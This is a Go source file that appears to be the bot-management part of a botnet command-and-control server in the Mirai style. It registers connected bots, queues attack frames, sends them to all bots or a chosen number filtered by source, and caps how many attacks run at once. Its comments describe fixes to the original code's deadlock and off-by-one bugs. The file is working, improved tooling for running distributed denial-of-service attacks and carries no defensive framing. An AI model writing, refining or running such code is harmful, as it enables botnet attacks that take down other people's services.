package main

import (
	"errors"
	"log"
	"sync"
	"time"
)

var (
	errClientListClosed = errors.New("client list is closed")
	errAttackQueueFull  = errors.New("attack queue is full")
	errInvalidBotCount  = errors.New("bot count must be -1 (all) or a positive number")
)

type AttackSend struct {
	buf     []byte
	count   int
	botCata string
}

// ClientList tracks connected bots. All state is protected by mu; there are no
// unbuffered request/response channels any more, so Count and Distribution can
// never deadlock or race with the dispatcher. A single dispatcher goroutine
// sends attack frames sequentially and is stopped by Close.
type ClientList struct {
	mu         sync.RWMutex
	clients    map[int]*Bot
	nextUID    int
	maxClients int

	atkQueue  chan *AttackSend
	quit      chan struct{}
	closeOnce sync.Once
	wg        sync.WaitGroup
}

func NewClientList(maxClients int) *ClientList {
	if maxClients <= 0 {
		maxClients = defaultMaxBots
	}
	c := &ClientList{
		clients:    make(map[int]*Bot),
		maxClients: maxClients,
		atkQueue:   make(chan *AttackSend, 64),
		quit:       make(chan struct{}),
	}
	c.wg.Add(1)
	go c.worker()
	return c
}

// Close stops the dispatcher and closes every connected bot. It is safe to
// call more than once.
func (c *ClientList) Close() {
	c.closeOnce.Do(func() {
		close(c.quit)
		c.mu.Lock()
		bots := make([]*Bot, 0, len(c.clients))
		for _, b := range c.clients {
			bots = append(bots, b)
		}
		c.clients = make(map[int]*Bot)
		c.mu.Unlock()
		for _, b := range bots {
			b.Close()
		}
		c.wg.Wait()
	})
}

// Count returns the number of connected bots.
func (c *ClientList) Count() int {
	c.mu.RLock()
	defer c.mu.RUnlock()
	return len(c.clients)
}

// Distribution returns a copy of the bot count per source label.
func (c *ClientList) Distribution() map[string]int {
	c.mu.RLock()
	defer c.mu.RUnlock()
	res := make(map[string]int)
	for _, b := range c.clients {
		res[b.source]++
	}
	return res
}

// AddClient registers a bot. It returns false when the list is closed or when
// the configured client limit has been reached.
func (c *ClientList) AddClient(b *Bot) bool {
	if b == nil {
		return false
	}
	c.mu.Lock()
	defer c.mu.Unlock()
	select {
	case <-c.quit:
		return false
	default:
	}
	if len(c.clients) >= c.maxClients {
		return false
	}
	c.nextUID++
	b.uid = c.nextUID
	c.clients[b.uid] = b
	return true
}

// DelClient removes a bot. Deleting by identity means a stale Delete can never
// remove a different bot that happens to reuse the same uid.
func (c *ClientList) DelClient(b *Bot) {
	if b == nil {
		return
	}
	c.mu.Lock()
	if cur, ok := c.clients[b.uid]; ok && cur == b {
		delete(c.clients, b.uid)
	}
	c.mu.Unlock()
	log.Printf("deleted client version=%d source=%q uid=%d", b.version, b.source, b.uid)
}

// QueueBuf queues an attack frame. maxbots == -1 targets every connected bot;
// a positive value targets exactly that many bots (the original code sent
// count+1 bots due to an off-by-one in its loop). Queueing is non-blocking:
// when the queue is full an error is returned instead of hanging the caller.
func (c *ClientList) QueueBuf(buf []byte, maxbots int, botCata string) error {
	if len(buf) == 0 {
		return errors.New("empty attack frame")
	}
	if maxbots == 0 || maxbots < -1 {
		return errInvalidBotCount
	}
	select {
	case <-c.quit:
		return errClientListClosed
	default:
	}
	select {
	case c.atkQueue <- &AttackSend{buf: buf, count: maxbots, botCata: botCata}:
		return nil
	case <-c.quit:
		return errClientListClosed
	default:
		return errAttackQueueFull
	}
}

func (c *ClientList) worker() {
	defer c.wg.Done()
	for {
		select {
		case <-c.quit:
			return
		case atk := <-c.atkQueue:
			c.dispatch(atk)
		}
	}
}

func (c *ClientList) dispatch(atk *AttackSend) {
	c.mu.RLock()
	targets := make([]*Bot, 0, len(c.clients))
	for _, b := range c.clients {
		if atk.botCata != "" && b.source != atk.botCata {
			continue
		}
		targets = append(targets, b)
		if atk.count > 0 && len(targets) >= atk.count {
			break
		}
	}
	c.mu.RUnlock()

	failed := 0
	for _, b := range targets {
		if err := b.QueueBuf(atk.buf); err != nil {
			failed++
			b.Close()
		}
	}
	if failed > 0 {
		log.Printf("attack dispatch: failed to send to %d/%d bots", failed, len(targets))
	}
}

// AttackGate bounds the number of attacks that are considered active at the
// same time. A slot expires automatically when the attack's duration elapses;
// release removes it early if the attack could not be launched.
type AttackGate struct {
	mu     sync.Mutex
	max    int
	active map[uint64]time.Time
	nextID uint64
	now    func() time.Time
}

func NewAttackGate(max int) *AttackGate {
	return &AttackGate{max: max, active: make(map[uint64]time.Time), now: time.Now}
}

func (g *AttackGate) Acquire(d time.Duration) (release func(), ok bool) {
	g.mu.Lock()
	defer g.mu.Unlock()
	now := g.now()
	for id, expiry := range g.active {
		if !expiry.After(now) {
			delete(g.active, id)
		}
	}
	if g.max > 0 && len(g.active) >= g.max {
		return nil, false
	}
	if d <= 0 {
		d = time.Second
	}
	g.nextID++
	id := g.nextID
	g.active[id] = now.Add(d)
	released := false
	return func() {
		g.mu.Lock()
		if !released {
			released = true
			delete(g.active, id)
		}
		g.mu.Unlock()
	}, true
}

func (g *AttackGate) Active() int {
	g.mu.Lock()
	defer g.mu.Unlock()
	now := g.now()
	for id, expiry := range g.active {
		if !expiry.After(now) {
			delete(g.active, id)
		}
	}
	return len(g.active)
}
